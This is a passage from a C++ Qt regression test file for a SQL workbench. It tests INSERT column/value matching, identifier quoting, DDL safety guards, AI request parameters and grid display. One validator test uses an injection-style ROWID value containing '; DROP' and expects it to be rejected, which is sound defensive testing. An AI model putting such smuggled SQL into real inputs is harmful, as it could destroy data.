#include "workbench_regression_test.hpp"
#include "sql_outline.hpp"
#include "sql_workspace_usages_dialog.hpp"

void WorkbenchRegressionTest::testInsertProjectionPairs() {
    using D = quesail::sql::Dialect;
    const auto pair = [](D dialect, QString text, int ordinal, QString value = {}) {
        const int caret = int(text.indexOf('|'));
        QVERIFY(caret >= 0);
        text.remove(caret, 1);
        const auto match = quesail::findInsertColumnValuePair(text, caret, dialect);
        QCOMPARE(match.valid, ordinal >= 0);
        if (ordinal < 0)
            return;
        QCOMPARE(match.columnIndex, ordinal);
        QCOMPARE(match.columnCount, 3);
        QCOMPARE(match.columnName, QString("abc").mid(ordinal, 1));
        QCOMPARE(text.mid(match.colStart, match.colLength), match.columnName);
        QCOMPARE(text.mid(match.valStart, match.valLength), value);
    };
    const QString insert = QStringLiteral("SELECT '🌱;';\nINSERT INTO dst(a,b,c) ");
    for (auto dialect : {D::SQLServer, D::MySQL, D::PostgreSQL, D::SQLite, D::Oracle}) {
        pair(dialect, insert + "SELECT DISTINCT x, COALESCE(y, '甲,|乙') AS n, z FROM src",
             1, "COALESCE(y, '甲,乙') AS n");
        pair(dialect, insert + "SELECT count(*), 2 * 3, (SELECT |1 FROM src)", 2, "(SELECT 1 FROM src)");
        pair(dialect, "INSERT INTO dst(a,|b,c) SELECT x, /*,*/ y, z FROM src", 1, "y");
        pair(dialect, insert + "SELECT x, y, z FROM src UNION ALL SELECT 4,|5,6", 1, "5");
        pair(dialect, insert + "SELECT x, | FROM src", 1);
        pair(dialect, insert + "SELECT 1,2, |", 2);
        pair(dialect, insert + "VALUES (1,,|3)", 2, "3");
        pair(dialect, insert + "VALUES (1,2,3), (4, |", 1);
        pair(dialect, insert + "VALUES (1,2,3), (4, COALESCE(|5, 6", 1, "COALESCE(5, 6");
        pair(dialect, insert + "VALUES (1, 2;\nSELECT |3", -1);
        pair(dialect, insert + "VALUES (1, 2, 3, |4", -1);
        pair(dialect, insert + "SELECT a, t.*, |z FROM src t", -1);
        pair(dialect, insert + "SELECT a,b,c FROM s WHERE a IN (SELECT |x FROM t)", -1);
        pair(dialect, "INSERT INTO dst SELECT |x,y,z FROM s", -1);
    }
    pair(D::SQLServer, insert + "SELECT TOP (10) PERCENT WITH TIES |x, y, z FROM src ORDER BY x", 0, "x");
    pair(D::SQLServer, insert + "SELECT TOP |10 x, y, z FROM src", -1);
    pair(D::SQLServer, "INSERT TOP (1+1) INTO dst WITH (TABLOCK) (a,b,c) VALUES (1,|2,3)", 1, "2");
    pair(D::SQLServer, insert + "OUTPUT inserted.a INTO log(id) VALUES (1,|2,3)", 1, "2");
    pair(D::SQLServer, insert + "OUTPUT inserted.|a INTO log(id) SELECT 1,2,3", -1);
    pair(D::SQLServer, "INSERT INTO dst OUTPUT inserted.a INTO log(id) VALUES (|1)", -1);
    pair(D::MySQL, insert + "VALUES ROW(1,2,3), ROW(4,COALESCE(|5,'🌱,1'),6)", 1, "COALESCE(5,'🌱,1')");
    pair(D::MySQL, "INSERT INTO dst PARTITION(p0,p1) (a,b,c) VALUES (|1,2,3)", 0, "1");
    pair(D::MySQL, insert + "VALUES (1,2,3) ON DUPLICATE KEY UPDATE c=VALUES(|c)", -1);
    pair(D::MySQL, insert + "VALUES ROW(1,2,3), ROW|", -1);
    pair(D::PostgreSQL, insert + "VALUES ROW(1,|2,3)", -1);
    pair(D::PostgreSQL, insert + "OVERRIDING SYSTEM VALUE VALUES (1,|2,3)", 1, "2");
    pair(D::PostgreSQL, insert + "OVERRIDING USER VALUE SELECT 1,|2,3", 1, "2");
    pair(D::PostgreSQL, insert + "OVERRIDING SYSTEM |VALUE", -1);
    pair(D::SQLServer, insert + "SELECT 1,2,3\nGO -- end\nSELECT |4", -1);
    pair(D::PostgreSQL, insert + "WITH q AS (SELECT 1) SELECT 1, |2, 3 FROM q", 1, "2");
    pair(D::PostgreSQL, insert + "SELECT DISTINCT ON (x,y) |x, y, z FROM src", 0, "x");
    pair(D::PostgreSQL, insert + "SELECT ARRAY[1,2], |2, 3", 1, "2");
    pair(D::PostgreSQL, insert + "VALUES (ARRAY[1,2], |2, 3)", 1, "2");
    pair(D::PostgreSQL, insert + "SELECT 1,2,3 RETURNING |b", -1);
}

void WorkbenchRegressionTest::testSprintB2SqlEditorHelpers() {
    const QString sql =
        QStringLiteral("-- 注释不影响匹配\n"
                       "INSERT INTO users (id, email, full_name, note)\n"
                       "VALUES (1, 'a,b@example.com', COALESCE('张', '三'), 'ok'),\n"
                       "       (2, 'second@example.com', '李四', 'row2');");

    // Cursor on email value in row 1
    const int row1EmailPos = sql.indexOf(QStringLiteral("a,b@example.com"));
    const auto m1 = quesail::findInsertColumnValuePair(sql, row1EmailPos + 3, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m1.valid);
    QCOMPARE(m1.columnIndex, 1);
    QCOMPARE(m1.columnCount, 4);
    QCOMPARE(m1.columnName, QStringLiteral("email"));
    QCOMPARE(sql.mid(m1.colStart, m1.colLength), QStringLiteral("email"));
    QCOMPARE(sql.mid(m1.valStart, m1.valLength), QStringLiteral("'a,b@example.com'"));

    // Cursor inside nested COALESCE in row 1 (after Chinese UTF-8 multibyte text)
    const int coalescePos = sql.indexOf(QStringLiteral("'三'"));
    const auto m2 = quesail::findInsertColumnValuePair(sql, coalescePos + 1, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m2.valid);
    QCOMPARE(m2.columnIndex, 2);
    QCOMPARE(m2.columnName, QStringLiteral("full_name"));
    QCOMPARE(sql.mid(m2.valStart, m2.valLength), QStringLiteral("COALESCE('张', '三')"));

    // Cursor on second value in multi-row tuple 2
    const int row2Pos = sql.indexOf(QStringLiteral("'row2'"));
    const auto m3 = quesail::findInsertColumnValuePair(sql, row2Pos + 2, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m3.valid);
    QCOMPARE(m3.columnIndex, 3);
    QCOMPARE(m3.columnName, QStringLiteral("note"));
    QCOMPARE(sql.mid(m3.valStart, m3.valLength), QStringLiteral("'row2'"));

    // Cursor on column name pairs with tuple 1
    const int colNotePos = sql.indexOf(QStringLiteral("note)"));
    const auto m4 = quesail::findInsertColumnValuePair(sql, colNotePos + 1, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(m4.valid);
    QCOMPARE(m4.columnIndex, 3);
    QCOMPARE(sql.mid(m4.valStart, m4.valLength), QStringLiteral("'ok'"));

    // Object identifier lookup at cursor
    const QString query = QStringLiteral("SELECT * FROM \"sales\".\"orders\" JOIN customers ON 1=1;");
    const auto qIdent = quesail::findObjectIdentifierAtCursor(
        query, query.indexOf(QStringLiteral("orders")) + 2, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(qIdent.valid);
    QCOMPARE(qIdent.schema, QStringLiteral("sales"));
    QCOMPARE(qIdent.object, QStringLiteral("orders"));

    const auto uIdent = quesail::findObjectIdentifierAtCursor(
        query, query.indexOf(QStringLiteral("customers")) + 3, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(uIdent.valid);
    QVERIFY(uIdent.schema.isEmpty());
    QCOMPARE(uIdent.object, QStringLiteral("customers"));
}

void WorkbenchRegressionTest::testSprintCDamengVarcharAndOracleRowId() {
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR(100)"), QStringLiteral("C"), 100, 300),
             QStringLiteral("VARCHAR(100 CHAR)"));
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR(300)"), QStringLiteral("B"), 100, 300),
             QStringLiteral("VARCHAR(300 BYTE)"));
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR2(120)"), QString(), 0, 0, QStringLiteral("CHAR")),
             QStringLiteral("VARCHAR2(120 CHAR)"));
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("INT"), QStringLiteral("B"), 0, 4, QStringLiteral("CHAR")),
             QStringLiteral("INT"));

    QCOMPARE(quesail::applyDamengVarcharUnitPreference(QStringLiteral("varchar(64)"), QStringLiteral("char")),
             QStringLiteral("VARCHAR(64 CHAR)"));
    QCOMPARE(quesail::applyDamengVarcharUnitPreference(QStringLiteral("VARCHAR(64 BYTE)"), QStringLiteral("CHAR")),
             QStringLiteral("VARCHAR(64 BYTE)"));

    QVERIFY(quesail::isValidOracleRowId(QStringLiteral("AAAR3qAAEAAAACHAAA")));
    QVERIFY(!quesail::isValidOracleRowId(QString()));
    QVERIFY(!quesail::isValidOracleRowId(QStringLiteral("BAD ROWID; DROP")));

    // Oracle PK alter with lowercase custom constraint name must quote both DROP and ADD cleanly;
    // system-generated SYS_C* constraint names must not be reused on ADD CONSTRAINT.
    quesail::ConnectionProfile ora;
    ora.driver = quesail::DatabaseKind::Oracle;
    quesail::TableDefinition before;
    before.exists = true;
    before.node.schema = QStringLiteral("APP");
    before.node.object = QStringLiteral("ITEMS");
    before.primaryKeyName = QStringLiteral("pk_items_custom");
    quesail::TableColumn c1;
    c1.originalName = c1.name = QStringLiteral("ID");
    c1.type = QStringLiteral("NUMBER(10,0)");
    c1.nullable = false;
    c1.primaryKey = 1;
    quesail::TableColumn c2;
    c2.originalName = c2.name = QStringLiteral("CODE");
    c2.type = QStringLiteral("VARCHAR2(32 BYTE)");
    c2.nullable = false;
    before.columns = {c1, c2};

    quesail::TableDefinition after = before;
    after.columns[1].primaryKey = 2;
    const QStringList customStmts = quesail::tableChangeSql(ora, before, after);
    QVERIFY(customStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" DROP CONSTRAINT \"pk_items_custom\"")));
    QVERIFY(customStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" ADD CONSTRAINT \"pk_items_custom\" PRIMARY KEY (\"ID\", \"CODE\")")));

    before.primaryKeyName = QStringLiteral("SYS_C0012345");
    after.primaryKeyName = before.primaryKeyName;
    const QStringList sysStmts = quesail::tableChangeSql(ora, before, after);
    QVERIFY(sysStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" DROP CONSTRAINT \"SYS_C0012345\"")));
    QVERIFY(sysStmts.contains(QStringLiteral("ALTER TABLE \"APP\".\"ITEMS\" ADD PRIMARY KEY (\"ID\", \"CODE\")")));
}

void WorkbenchRegressionTest::testSprintDAiTemperatureAndGridEnhancements() {
    // 1. AI sampling temperature persistence, clamping, and protocol omission rules
    QTemporaryDir aiDir;
    QVERIFY(aiDir.isValid());
    const QString workspace = quesail::localStorePath(aiDir.path());

    quesail::AiProfile pLow;
    pLow.id = QStringLiteral("temp-low");
    pLow.name = QStringLiteral("Low Temp");
    pLow.endpoint = QStringLiteral("https://api.example.com/v1/chat/completions");
    pLow.model = QStringLiteral("gpt-4o");
    pLow.temperature = 0.2;

    quesail::AiProfile pDefault;
    pDefault.id = QStringLiteral("temp-default");
    pDefault.name = QStringLiteral("Default Temp");
    pDefault.endpoint = QStringLiteral("https://api.example.com/v1/responses");
    pDefault.api = quesail::AiApi::OpenAiResponses;
    pDefault.model = QStringLiteral("gpt-4o");

    quesail::AiProfile pClamped;
    pClamped.id = QStringLiteral("temp-clamped");
    pClamped.name = QStringLiteral("Clamped Temp");
    pClamped.endpoint = QStringLiteral("https://api.anthropic.com/v1/messages");
    pClamped.api = quesail::AiApi::AnthropicMessages;
    pClamped.model = QStringLiteral("claude-sonnet");
    pClamped.temperature = 3.5;

    quesail::saveAiProfiles(workspace, {{pLow, pDefault, pClamped}, pLow.id});
    const auto reloaded = quesail::loadAiProfiles(workspace);
    QCOMPARE(reloaded.entries.size(), 3);
    QVERIFY(reloaded.entries[0].temperature.has_value());
    QCOMPARE(*reloaded.entries[0].temperature, 0.2);
    QVERIFY(!reloaded.entries[1].temperature.has_value());
    QVERIFY(reloaded.entries[2].temperature.has_value());
    QCOMPARE(*reloaded.entries[2].temperature, 2.0);

    const auto chatReq = quesail::aiModelRequest(reloaded.entries[0], {});
    QVERIFY(chatReq.temperature.has_value());
    QCOMPARE(*chatReq.temperature, 0.2);
    const QJsonArray msgs{QJsonObject{{"role", "user"}, {"content", "SELECT 1"}}};
    const QJsonObject chatBody = quesail::aiProviderBody(chatReq, msgs, {});
    QVERIFY(chatBody.contains(QStringLiteral("temperature")));
    QCOMPARE(chatBody.value(QStringLiteral("temperature")).toDouble(), 0.2);

    auto chatReasoning = chatReq;
    chatReasoning.reasoning = QStringLiteral("medium");
    QVERIFY(!quesail::aiProviderBody(chatReasoning, msgs, {}).contains(QStringLiteral("temperature")));

    auto respReq = quesail::aiModelRequest(reloaded.entries[1], {});
    QVERIFY(!quesail::aiProviderBody(respReq, msgs, {}).contains(QStringLiteral("temperature")));
    respReq.temperature = 0.2;
    QCOMPARE(quesail::aiProviderBody(respReq, msgs, {}).value(QStringLiteral("temperature")).toDouble(), 0.2);
    respReq.reasoning = QStringLiteral("high");
    QVERIFY(!quesail::aiProviderBody(respReq, msgs, {}).contains(QStringLiteral("temperature")));

    auto anthropicReq = quesail::aiModelRequest(reloaded.entries[2], {});
    anthropicReq.temperature = 1.6;
    const QJsonObject anthropicBody = quesail::aiProviderBody(anthropicReq, msgs, {});
    QCOMPARE(anthropicBody.value(QStringLiteral("temperature")).toDouble(), 1.0);
    anthropicReq.temperature.reset();
    QVERIFY(!quesail::aiProviderBody(anthropicReq, msgs, {}).contains(QStringLiteral("temperature")));

    // 2. ResultModel UTC timestamp formatting, NotEquals filter (including NULL preservation), and matching-cell highlight
    ResultModel resModel;
    quesail::QueryResult qr;
    qr.columns = {QStringLiteral("ts"), QStringLiteral("val"), QStringLiteral("tag")};
    qr.columnTypes = {QStringLiteral("bigint"), QStringLiteral("int"), QStringLiteral("varchar")};
    qr.rows = {
        {QVariant(1700000000LL), QVariant(42), QVariant(QStringLiteral("Alpha"))},
        {QVariant(1700000000123LL), QVariant(42LL), QVariant(QStringLiteral("beta"))},
        {QVariant(1700000000LL), QVariant(99), QVariant()}
    };
    resModel.setResult(qr);

    resModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixSecondsUtc);
    QCOMPARE(resModel.data(resModel.index(0, 0), Qt::DisplayRole).toString(),
             QStringLiteral("2023-11-14 22:13:20 UTC"));
    resModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixMillisecondsUtc);
    QCOMPARE(resModel.data(resModel.index(1, 0), Qt::DisplayRole).toString(),
             QStringLiteral("2023-11-14 22:13:20.123 UTC"));

    resModel.setFilter(ResultModel::Filter{2, ResultModel::FilterOperator::NotEquals, QStringLiteral("alpha")});
    QCOMPARE(resModel.rowCount(), 2);
    QCOMPARE(resModel.data(resModel.index(0, 2), Qt::DisplayRole).toString(), QStringLiteral("beta"));
    QCOMPARE(resModel.data(resModel.index(1, 2), Qt::DisplayRole).toString(), QStringLiteral("NULL"));
    resModel.setFilter(std::nullopt);
    QCOMPARE(resModel.rowCount(), 3);

    resModel.setHighlightMatchingValues(true);
    resModel.setHighlightedMatchValue(QVariant(42));
    QVERIFY(resModel.data(resModel.index(0, 1), Qt::BackgroundRole).value<QColor>().isValid());
    QVERIFY(resModel.data(resModel.index(1, 1), Qt::BackgroundRole).value<QColor>().isValid());
    QVERIFY(!resModel.data(resModel.index(2, 1), Qt::BackgroundRole).isValid());
    QVERIFY(!resModel.data(resModel.index(2, 2), Qt::BackgroundRole).isValid());
    resModel.setHighlightMatchingValues(false);
    QVERIFY(!resModel.data(resModel.index(0, 1), Qt::BackgroundRole).isValid());

    // 3. DataGridModel Unix timestamp display vs raw EditRole, and matching-cell highlight vs dirty/deleted precedence
    DataGridModel gridModel;
    quesail::DataPageResult page;
    page.editable = true;
    quesail::TableColumn cTs;
    cTs.name = QStringLiteral("created_at");
    cTs.type = QStringLiteral("bigint");
    quesail::TableColumn cState;
    cState.name = QStringLiteral("status");
    cState.type = QStringLiteral("varchar(32)");
    page.schema.columns = {cTs, cState};
    page.result.columns = {cTs.name, cState.name};
    page.result.rows = {
        {QVariant(1700000000LL), QVariant(QStringLiteral("active"))},
        {QVariant(1700000005LL), QVariant(QStringLiteral("active"))},
        {QVariant(1700000010LL), QVariant(QStringLiteral("active"))}
    };
    gridModel.setPage(page);
    gridModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixSecondsUtc);
    QCOMPARE(gridModel.data(gridModel.index(0, 0), Qt::DisplayRole).toString(),
             QStringLiteral("2023-11-14 22:13:20 UTC"));
    QCOMPARE(gridModel.data(gridModel.index(0, 0), Qt::EditRole).toLongLong(), 1700000000LL);

    gridModel.setHighlightMatchingValues(true);
    gridModel.setHighlightedMatchValue(QVariant(QStringLiteral("active")));
    const QColor matchColor = gridModel.data(gridModel.index(0, 1), Qt::BackgroundRole).value<QColor>();
    QVERIFY(matchColor.isValid());

    QVERIFY(gridModel.setData(gridModel.index(1, 1), QVariant(QStringLiteral("active")), Qt::EditRole));
    gridModel.rows[1].touched.insert(1);
    const QColor touchedBg = gridModel.data(gridModel.index(1, 1), Qt::BackgroundRole).value<QColor>();
    QVERIFY(touchedBg.isValid() && touchedBg != matchColor);

    gridModel.deleteRows({2});
    const QColor deletedBg = gridModel.data(gridModel.index(2, 1), Qt::BackgroundRole).value<QColor>();
    QVERIFY(deletedBg.isValid() && deletedBg != matchColor && deletedBg != touchedBg);
    QCOMPARE(gridModel.data(gridModel.index(0, 1), Qt::BackgroundRole).value<QColor>(), matchColor);
}

void WorkbenchRegressionTest::testSprintEGridCommentsDdlGuardAndMinimalQuoting() {
    // 1. Grid & CellInspectorDrawer column comments
    ResultModel resModel;
    quesail::QueryResult qr;
    qr.columns = {QStringLiteral("cust_id"), QStringLiteral("status")};
    qr.columnTypes = {QStringLiteral("bigint"), QStringLiteral("varchar(16)")};
    qr.rows = {{QVariant(101), QVariant(QStringLiteral("ACTIVE"))}};
    resModel.setResult(qr);
    resModel.setColumnComments({QStringLiteral("客户主键"), QStringLiteral("账号状态")});
    resModel.setShowColumnComments(true);
    QVERIFY(resModel.headerData(0, Qt::Horizontal, Qt::DisplayRole).toString().contains(QStringLiteral("客户主键")));
    QVERIFY(resModel.headerData(0, Qt::Horizontal, Qt::ToolTipRole).toString().contains(QStringLiteral("客户主键")));
    resModel.setShowColumnComments(false);
    QVERIFY(!resModel.headerData(0, Qt::Horizontal, Qt::DisplayRole).toString().contains(QStringLiteral("客户主键")));
    QVERIFY(resModel.headerData(0, Qt::Horizontal, Qt::ToolTipRole).toString().contains(QStringLiteral("客户主键")));

    DataGridModel gridModel;
    quesail::DataPageResult page;
    quesail::TableColumn c1;
    c1.name = QStringLiteral("order_no");
    c1.type = QStringLiteral("varchar(32)");
    c1.comment = QStringLiteral("订单编号");
    page.schema.columns = {c1};
    page.result.columns = {c1.name};
    page.result.rows = {{QVariant(QStringLiteral("ORD-1"))}};
    gridModel.setPage(page);
    gridModel.setShowColumnComments(true);
    QVERIFY(gridModel.headerData(0, Qt::Horizontal, Qt::DisplayRole).toString().contains(QStringLiteral("订单编号")));
    QVERIFY(gridModel.headerData(0, Qt::Horizontal, Qt::ToolTipRole).toString().contains(QStringLiteral("订单编号")));

    quesail::ui::CellInspectorDrawer drawer;
    drawer.inspectRow(qr.columns, qr.rows.first(), 0, QStringLiteral("bigint"),
                      {QStringLiteral("客户主键"), QStringLiteral("账号状态")});
    auto *transposeTable = drawer.findChild<QTableView *>(QStringLiteral("cellInspectorTransposeTable"));
    QVERIFY(transposeTable != nullptr);
    QCOMPARE(transposeTable->model()->columnCount(), 4);
    QCOMPARE(transposeTable->model()->index(0, 3).data(Qt::DisplayRole).toString(), QStringLiteral("客户主键"));
    QCOMPARE(transposeTable->model()->index(1, 3).data(Qt::DisplayRole).toString(), QStringLiteral("账号状态"));

    // 2. DDL safety guard (Allow / Confirm / Block)
    quesail::QuerySafetyPolicy allowPolicy;
    allowPolicy.ddlGuard = quesail::DdlGuardMode::Allow;
    QVERIFY(quesail::inspectQuerySafety(quesail::DatabaseKind::MySQL,
                                        QStringLiteral("ALTER TABLE tmp_logs ADD COLUMN note TEXT"), allowPolicy).isEmpty());

    quesail::QuerySafetyPolicy confirmPolicy;
    confirmPolicy.ddlGuard = quesail::DdlGuardMode::Confirm;
    const auto confirmFindings = quesail::inspectQuerySafety(
        quesail::DatabaseKind::PostgreSQL,
        QStringLiteral("/* lead */ ALTER TABLE public.users ADD COLUMN flag int"),
        confirmPolicy);
    QCOMPARE(confirmFindings.size(), 1);
    QCOMPARE(confirmFindings[0].risk, quesail::QueryRisk::DdlRestricted);
    QCOMPARE(confirmFindings[0].operation, QStringLiteral("ALTER"));
    QVERIFY(quesail::requiresQueryConfirmation(confirmFindings[0], confirmPolicy));

    quesail::QuerySafetyPolicy blockPolicy;
    blockPolicy.ddlGuard = quesail::DdlGuardMode::Block;
    QVERIFY(quesail::mightNeedQuerySafety(quesail::DatabaseKind::Oracle, QStringLiteral("CREATE TABLE t (id INT)")));
    const auto blockFindings = quesail::inspectQuerySafety(
        quesail::DatabaseKind::Oracle, QStringLiteral("CREATE TABLE t (id INT)"), blockPolicy);
    QCOMPARE(blockFindings.size(), 1);
    QCOMPARE(blockFindings[0].risk, quesail::QueryRisk::DdlRestricted);
    QVERIFY(quesail::requiresQueryConfirmation(blockFindings[0], blockPolicy));

    // 3. Minimal SQL identifier quoting (catalog, quick filter, export)
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("EMP_ID"), quesail::DatabaseKind::Oracle,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("EMP_ID"));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("emp_id"), quesail::DatabaseKind::Oracle,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"emp_id\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("NUMBER"), quesail::DatabaseKind::Oracle,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"NUMBER\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("order_id"), quesail::DatabaseKind::PostgreSQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("order_id"));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("OrderId"), quesail::DatabaseKind::PostgreSQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"OrderId\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("user"), quesail::DatabaseKind::PostgreSQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"user\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("user_name"), quesail::DatabaseKind::MySQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("user_name"));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("group"), quesail::DatabaseKind::MySQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("`group`"));

    QCOMPARE(quesail::buildQuickFilterSql(QStringLiteral("user_name"), QVariant(QStringLiteral("alice")),
                                          quesail::QuickFilterOp::Equals, quesail::DatabaseKind::PostgreSQL,
                                          quesail::IdentifierQuoting::Minimal),
             QStringLiteral("user_name = 'alice'"));
    const QString insertMinimal = QString::fromUtf8(quesail::exportInsertRows(
        qr, quesail::DatabaseKind::MySQL, {}, QStringLiteral("customers"), quesail::cancellation(),
        false, {}, quesail::ExportOptions{true}));
    QVERIFY(insertMinimal.contains(QStringLiteral("INSERT INTO customers (cust_id, `status`)")));

    // 4. SELECT / UPDATE SET space-triggered completion targets
    const QString selSql = QStringLiteral("SELECT  FROM public.users u");
    const auto selTargets = quesail::findSelectOrSetCompletionTargets(selSql, 7, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(selTargets.active);
    QVERIFY(selTargets.tables.contains(QStringLiteral("public.users")));

    const QString updSql = QStringLiteral("UPDATE orders SET ");
    const auto updTargets = quesail::findSelectOrSetCompletionTargets(updSql, updSql.size(), quesail::sql::Dialect::MySQL);
    QVERIFY(updTargets.active);
    QVERIFY(updTargets.tables.contains(QStringLiteral("orders")));
}

void WorkbenchRegressionTest::testSprintFTransferMappingTriggersAndOutline() {
    // 1. Target column rename mapping
    quesail::ColumnTypeMapping map;
    map.columnName = QStringLiteral("src_col");
    QCOMPARE(map.effectiveTargetColumnName(), QStringLiteral("src_col"));
    map.targetColumnName = QStringLiteral("  dst_col  ");
    QCOMPARE(map.effectiveTargetColumnName(), QStringLiteral("dst_col"));

    // 2. Trigger enable/disable SQL generation
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::Oracle));
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::Dameng));
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::PostgreSQL));
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::SQLServer));

    quesail::CatalogNode oraTrig;
    oraTrig.kind = QStringLiteral("trigger");
    oraTrig.schema = QStringLiteral("HR");
    oraTrig.object = QStringLiteral("TRG_EMP_AUDIT");
    QCOMPARE(quesail::triggerToggleSql(quesail::DatabaseKind::Oracle, oraTrig, false),
             QStringLiteral("ALTER TRIGGER \"HR\".\"TRG_EMP_AUDIT\" DISABLE"));
    QCOMPARE(quesail::triggerToggleSql(quesail::DatabaseKind::Oracle, oraTrig, true),
             QStringLiteral("ALTER TRIGGER \"HR\".\"TRG_EMP_AUDIT\" ENABLE"));

    quesail::CatalogNode pgTrig;
    pgTrig.kind = QStringLiteral("trigger");
    pgTrig.schema = QStringLiteral("public");
    pgTrig.object = QStringLiteral("audit_bi");
    QVERIFY(quesail::triggerToggleSql(quesail::DatabaseKind::PostgreSQL, pgTrig, true).isEmpty());
    pgTrig.tableProperties.insert(QStringLiteral("table"), QStringLiteral("orders"));
    QCOMPARE(quesail::triggerToggleSql(quesail::DatabaseKind::PostgreSQL, pgTrig, false),
             QStringLiteral("ALTER TABLE \"public\".\"orders\" DISABLE TRIGGER \"audit_bi\""));

    // 3. Routine/Package outline extraction (UTF-16 offsets + 1-based lines)
    const QString pkgBody = QStringLiteral(
        "CREATE OR REPLACE PACKAGE BODY hr_pkg AS\n"
        "  -- 注释函数\n"
        "  FUNCTION calc_bonus(p_id NUMBER) RETURN NUMBER IS\n"
        "  BEGIN\n"
        "    RETURN 100;\n"
        "  END calc_bonus;\n"
        "  PROCEDURE sync_dept(p_dept NUMBER) IS\n"
        "  BEGIN\n"
        "    NULL;\n"
        "  END PROCEDURE;\n"
        "END hr_pkg;\n");
    const auto members = quesail::extractRoutineOutlineMembers(pkgBody, quesail::sql::Dialect::Oracle);
    QCOMPARE(members.size(), 2);
    QCOMPARE(members[0].kind, QStringLiteral("FUNCTION"));
    QCOMPARE(members[0].name, QStringLiteral("calc_bonus"));
    QCOMPARE(members[0].line, 3);
    QVERIFY(pkgBody.mid(members[0].offset).startsWith(QStringLiteral("FUNCTION")));
    QCOMPARE(members[1].kind, QStringLiteral("PROCEDURE"));
    QCOMPARE(members[1].name, QStringLiteral("sync_dept"));
    QCOMPARE(members[1].line, 7);

    // 4. Configurable catalog object limit precedence
    quesail::ConnectionProfile conn;
    conn.advanced.catalogObjectLimit = 3500;
    quesail::CatalogNode folder;
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 1000), 3500);
    folder.tableProperties.insert(QStringLiteral("catalogObjectLimit"), 15000);
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 1000), 15000);
    folder.tableProperties.insert(QStringLiteral("catalogObjectLimit"), 999999);
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 1000), 50000);
    conn.advanced.catalogObjectLimit = 0;
    folder.tableProperties.clear();
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 2500), 2500);
}

void WorkbenchRegressionTest::testSprintGKerberosMysqlWslAndTeamSyncRemote() {
    // 1. Kerberos GSSAPI spec round-trip & CLI arg builders
    quesail::CloudAuthSpec krb;
    krb.provider = quesail::CloudAuthProvider::KerberosGssapi;
    krb.krb5ConfigPath = QStringLiteral("/etc/krb5-prod.conf");
    krb.kerberosPrincipal = QStringLiteral("dba@EXAMPLE.COM");
    krb.kerberosKeytabPath = QStringLiteral("/etc/security/dba.keytab");
    krb.kerberosServiceName = QStringLiteral("postgres");
    krb.kerberosUseTicketCache = false;

    const auto roundTripKrb = quesail::cloudAuthSpecFromJson(quesail::cloudAuthSpecToJson(krb));
    QCOMPARE(roundTripKrb, krb);
    const QStringList kinitArgs = quesail::buildKerberosInitArgs(krb);
    QVERIFY(kinitArgs.contains(QStringLiteral("-kt")));
    QVERIFY(kinitArgs.contains(QStringLiteral("/etc/security/dba.keytab")));
    QVERIFY(kinitArgs.contains(QStringLiteral("dba@EXAMPLE.COM")));
    QVERIFY(!quesail::buildKerberosListArgs(krb).isEmpty());

    // 2. Advanced options round-trip & MySQL text decoding override
    quesail::ConnectionProfile mysql;
    mysql.driver = quesail::DatabaseKind::MySQL;
    mysql.advanced.charset = QStringLiteral("latin1");
    mysql.advanced.clientTextEncoding = QStringLiteral("GB18030");
    mysql.advanced.restrictDdl = true;
    mysql.advanced.catalogObjectLimit = 5000;
    QCOMPARE(quesail::connectionCharset(mysql), QStringLiteral("latin1"));
    QCOMPARE(quesail::effectiveMySqlTextCodecName(mysql), QStringLiteral("GB18030"));

    quesail::ConnectionProfile restored;
    restored.driver = quesail::DatabaseKind::MySQL;
    quesail::readConnectionOptions(restored, quesail::connectionOptionsJson(mysql));
    QCOMPARE(restored.advanced, mysql.advanced);

    // 3. WSL SQLite path normalization
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("/tmp/local.db")),
             QStringLiteral("/tmp/local.db"));
#ifdef Q_OS_WIN
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("wsl://Ubuntu/home/app/data.db")),
             QStringLiteral("\\\\wsl.localhost\\Ubuntu\\home\\app\\data.db"));
